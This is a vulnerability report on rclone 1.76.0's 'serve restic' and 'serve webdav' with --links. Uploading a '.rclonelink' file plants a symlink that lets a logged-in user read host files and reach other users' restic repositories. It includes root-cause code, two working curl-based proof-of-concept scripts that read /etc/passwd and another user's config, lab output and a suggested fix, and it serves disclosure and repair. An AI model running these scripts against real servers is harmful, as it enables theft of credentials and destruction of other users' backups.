# serve restic and serve webdav with --links or --local-links let a client plant a symlink and read files outside the served root, and bypass --private-repos

## Summary

In rclone 1.76.0, a server started with `--links` on a local directory accepts an upload named `NAME.rclonelink` from a logged-in client and creates a real symlink `NAME` whose target is the uploaded body. Later requests for `NAME/...` are read through that symlink with no containment check.

I reproduced two effects with HTTP requests only:

1. `rclone serve restic --links --private-repos`: user alice reads, writes and deletes files in user bob's repository. A direct request for bob's path gets 403.
2. `rclone serve restic --links` and `rclone serve webdav --links`: a logged-in client reads files outside the served root, such as `/etc/passwd` and the server's htpasswd file.

Writes outside the served root are blocked by the existing `os.Root` protection. I confirmed that.

## Affected

- Product: rclone
- Version tested: 1.76.0, official image `rclone/rclone:1.76.0` (linux/arm64), commit e982ff36668f5130d94b4f70409babb3d964df42
- Commands: `serve restic` and `serve webdav` with `--links` or `--local-links` on a local directory. Both flags give the same result on both servers, and `--local-links` is the one the serve webdav documentation recommends. Without either flag the `.rclonelink` name is stored as a plain file and the reads return 404. Other servers built on the VFS probably behave like `serve webdav`; I tested only these two.
- Not tested: releases before 1.76.0.
- Default branch: `git log v1.76.0..origin/master` (13afa48, 2026-11-30) shows no change to `backend/local/local.go` or `cmd/serve/restic`. The only commit under `backend/local` is a Windows test fix. Master is likely affected. I did not build or run it.

## Root cause

With `--links`, the local back end stores a symlink as an object named `NAME.rclonelink` whose content is the link target. On upload, `Fs.symlink` in `backend/local/local.go` creates the link with any target:

```go
// symlink creates a symlink with the given target at localPath, removing
// any existing file or symlink there first. It goes through os.Root, which
// creates the link verbatim (the target may point anywhere, preserving a
// faithful backup) but refuses to create it through a planted symlink, and
// won't remove a directory in the way.
func (f *Fs) symlink(target, localPath string) (err error) {
	root, rel, err := f.osRoot(localPath)
	...
	if err := root.Remove(rel); err != nil && !os.IsNotExist(err) {
		return err
	}
	return root.Symlink(target, rel)
}
```

Writes go through `os.Root` (the fix for CVE-2026-54572), so a write through a link that leaves the root fails. Reads do not. `Object.Open` opens the joined path directly:

```go
	fd, err := file.Open(o.path)
```

`List` does the same for directories (`os.Stat(fsDirPath)` then `os.Open(fsDirPath)`), and the object lookup uses `os.Lstat`, which follows symlinks in parent directories. A request for `NAME/file` is therefore served from wherever `NAME` points.

In the restic server, `WithRemote` (`cmd/serve/restic/restic.go`) validates the URL path with `iofs.ValidPath`. That rejects `.` and `..` elements and accepts a name ending in `.rclonelink`:

```go
		if urlpath != "" && (urlpath == "." || !iofs.ValidPath(urlpath)) {
			http.Error(w, http.StatusText(http.StatusBadRequest), http.StatusBadRequest)
			return
		}
```

With `--private-repos`, `checkPrivate` compares only the first path segment with the logged-in user. A link at `/alice/x` with target `../bob` passes both checks. Because `../bob` stays inside the served root, `os.Root` allows writes and deletes through it too.

On `serve webdav`, a plain `PUT /x.rclonelink` creates the link, but the VFS then shows it as a link file and `GET /x/file` returns 404. Creating the directory first changes that. After `MKCOL /x`, `PUT /x.rclonelink` replaces the empty directory with the symlink (`root.Remove` succeeds on an empty directory, although the comment says it will not remove a directory), the VFS still holds `x` as a directory, and `GET /x/file` is served through the link. The read lasts while the server keeps its cached view of the directory. After a restart the planted path returns 404, and a new `MKCOL` and `PUT` under a fresh name works again.

## Reproduction

Server setup (restic on port 8094, webdav on port 8095):

```
printf 'alice:%s\nbob:%s\n' "$(openssl passwd -apr1 alicepw)" "$(openssl passwd -apr1 bobpw)" > htpasswd
rclone serve restic --addr :8094 --links --private-repos --htpasswd htpasswd /srv/restic
curl -u bob:bobpw -X POST 'http://127.0.0.1:8094/bob/?create=true'
curl -u bob:bobpw -X POST --data-binary 'bob-repository-config-canary-5512' http://127.0.0.1:8094/bob/config
rclone serve webdav --addr :8095 --links --user alice --pass alicepw /srv/webdav
```

Script for the restic server. It uses only alice's login:

```bash
#!/bin/bash
# rclone 1.76.0, "serve restic --links --private-repos": a logged-in user plants a symlink in
# their own repository path and uses it to reach another user's repository and the host filesystem.
#
# Usage: BASE=http://127.0.0.1:8094 ME=alice ME_PW=alicepw VICTIM=bob ./poc-restic.sh
# Needs: bash, curl. Run it only against a server you own. It creates two symlinks under /$ME/
# and creates then deletes one small file in /$VICTIM/keys/.
set -u
BASE=${BASE:-http://127.0.0.1:8094}; ME=${ME:-alice}; ME_PW=${ME_PW:-alicepw}; VICTIM=${VICTIM:-bob}
N=poc$$
req() { echo; echo "> $*"; curl -s -w '\n[HTTP %{http_code}]\n' -u "$ME:$ME_PW" "$@"; }

echo "== 1. Control: $ME asks for /$VICTIM/config directly (expect 403)"
req "$BASE/$VICTIM/config"

echo; echo "== 2. $ME uploads /$ME/$N.rclonelink with body ../$VICTIM (expect 200)"
req -X POST --data-binary "../$VICTIM" "$BASE/$ME/$N.rclonelink"

echo; echo "== 3. $ME reads $VICTIM's repository config through the link (expect 200 and the config)"
req "$BASE/$ME/$N/config"

echo; echo "== 4. $ME writes a file into $VICTIM's keys folder through the link (expect 200)"
req -X POST --data-binary "written-by-$ME" "$BASE/$ME/$N/keys/$N"

echo; echo "== 5. $ME deletes that file again through the link (expect 200)"
req -X DELETE "$BASE/$ME/$N/keys/$N"

echo; echo "== 6. $ME uploads /$ME/${N}root.rclonelink with body / (expect 200)"
req -X POST --data-binary "/" "$BASE/$ME/${N}root.rclonelink"

echo; echo "== 7. $ME reads /etc/passwd of the server host through the link (expect 200; first line shown)"
echo; echo "> GET $BASE/$ME/${N}root/etc/passwd"
curl -s -u "$ME:$ME_PW" "$BASE/$ME/${N}root/etc/passwd" | head -n 1
```

Output on my lab:

```
== 1. Control: alice asks for /bob/config directly (expect 403)

> http://127.0.0.1:8094/bob/config
Forbidden

[HTTP 403]

== 2. alice uploads /alice/poc637550.rclonelink with body ../bob (expect 200)

> -X POST --data-binary ../bob http://127.0.0.1:8094/alice/poc637550.rclonelink

[HTTP 200]

== 3. alice reads bob's repository config through the link (expect 200 and the config)

> http://127.0.0.1:8094/alice/poc637550/config
bob-repository-config-canary-5512
[HTTP 200]

== 4. alice writes a file into bob's keys folder through the link (expect 200)

> -X POST --data-binary written-by-alice http://127.0.0.1:8094/alice/poc637550/keys/poc637550

[HTTP 200]

== 5. alice deletes that file again through the link (expect 200)

> -X DELETE http://127.0.0.1:8094/alice/poc637550/keys/poc637550

[HTTP 200]

== 6. alice uploads /alice/poc637550root.rclonelink with body / (expect 200)

> -X POST --data-binary / http://127.0.0.1:8094/alice/poc637550root.rclonelink

[HTTP 200]

== 7. alice reads /etc/passwd of the server host through the link (expect 200; first line shown)

> GET http://127.0.0.1:8094/alice/poc637550root/etc/passwd
root:x:0:0:root:/root:/bin/sh
## After the run, as bob: his config is intact and the planted key file is gone
bob-repository-config-canary-5512
[HTTP 200]
```

Script for the webdav server:

```bash
#!/bin/bash
# rclone 1.76.0, "serve webdav --links": a logged-in user plants a symlink and reads a
# directory outside the served root.
#
# Usage: BASE=http://127.0.0.1:8095 ME=alice ME_PW=alicepw TARGET=/etc FILE=passwd ./poc-webdav.sh
# Needs: bash, curl. Run it only against a server you own. It creates one symlink in the served root.
set -u
BASE=${BASE:-http://127.0.0.1:8095}; ME=${ME:-alice}; ME_PW=${ME_PW:-alicepw}; TARGET=${TARGET:-/etc}; FILE=${FILE:-passwd}
N=poc$$
req() { echo; echo "> $*"; curl -s -w '\n[HTTP %{http_code}]\n' -u "$ME:$ME_PW" "$@"; }

echo "== 1. Create an empty directory /$N (expect 201)"
req -X MKCOL "$BASE/$N"

echo; echo "== 2. Upload /$N.rclonelink with body $TARGET (expect 201). rclone replaces the directory with a symlink."
req -X PUT --data-binary "$TARGET" "$BASE/$N.rclonelink"

echo; echo "== 3. Read $TARGET/$FILE of the server host through /$N/ (expect 200; first line shown)"
echo; echo "> GET $BASE/$N/$FILE"
curl -s -u "$ME:$ME_PW" "$BASE/$N/$FILE" | head -n 1
curl -s -o /dev/null -w '[HTTP %{http_code}, %{size_download} bytes]\n' -u "$ME:$ME_PW" "$BASE/$N/$FILE"
```

Output on my lab:

```
== 1. Create an empty directory /poc637562 (expect 201)

> -X MKCOL http://127.0.0.1:8095/poc637562
Created
[HTTP 201]

== 2. Upload /poc637562.rclonelink with body /etc (expect 201). rclone replaces the directory with a symlink.

> -X PUT --data-binary /etc http://127.0.0.1:8095/poc637562.rclonelink
Created
[HTTP 201]

== 3. Read /etc/passwd of the server host through /poc637562/ (expect 200; first line shown)

> GET http://127.0.0.1:8095/poc637562/passwd
root:x:0:0:root:/root:/bin/sh
[HTTP 200, 743 bytes]
```

Controls I ran:

- A request without credentials gets 401.
- alice asking for `/bob/config` directly gets 403 (step 1 of the first script).
- A write through a link to `/` aimed at `/tmp` returned 500 on restic and 405 on webdav, and `/tmp` stayed empty.
- On webdav, `PUT` of the link without the earlier `MKCOL` did not give a read (404).
- Through the link to `/` on the restic server I also downloaded the htpasswd file with both users' hashes, `/etc/shadow` (my lab container runs rclone as root), and a canary `rclone.conf` placed at the image's default config path.

## Impact

A user with a login on the server reads any file the rclone process can read. On my lab that included the htpasswd file with every user's password hash, other users' repositories and a canary `rclone.conf`. On a real server that file holds the credentials of every configured remote. I did not read a real one. With `--private-repos` the user also adds, overwrites and deletes files in another user's repository, so they can destroy that user's backups.

Limits: `--links` is off by default, the attacker needs a login with write access, and writes outside the served root fail.

`docs/content/local.md` says a symlink target "can point anywhere" and promises that rclone will not write through such a link. It says nothing about reads or about server clients creating links. The `--private-repos` part does not depend on that text: the restic help says the flag limits users to repositories under `/<username>/`. This is the same guarantee that GHSA-fqj9-69pf-6pjg restored for `..` in the URL path.

## Suggested CVSS

`CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` (7.6, high). Attack requirements are present because the server must run with `--links`.

`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` (8.1, high).

Both vectors describe the `--private-repos` setup. For the outside-root read alone, on a single-user server, integrity is not affected: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` (6.5, medium). The two parts have separate fixes, so splitting this into two advisories would be reasonable.

CWE-59, CWE-22, CWE-639.

## Suggested fix

For restic: in `WithRemote`, answer 400 when any path element ends in `.rclonelink`. The restic layout has no use for such names. After the change, step 2 of the first script returns 400.

For the local back end with `--links`: open objects and directories for reading through `os.Root`, as writes already are (`Open`, `List`, and the stat in `NewObject`), so a read through a link that leaves the root fails. Make `Fs.symlink` refuse to replace an existing directory, as its comment says. An in-root link such as `../bob` still crosses users after that change, so the restic check above is needed as well.
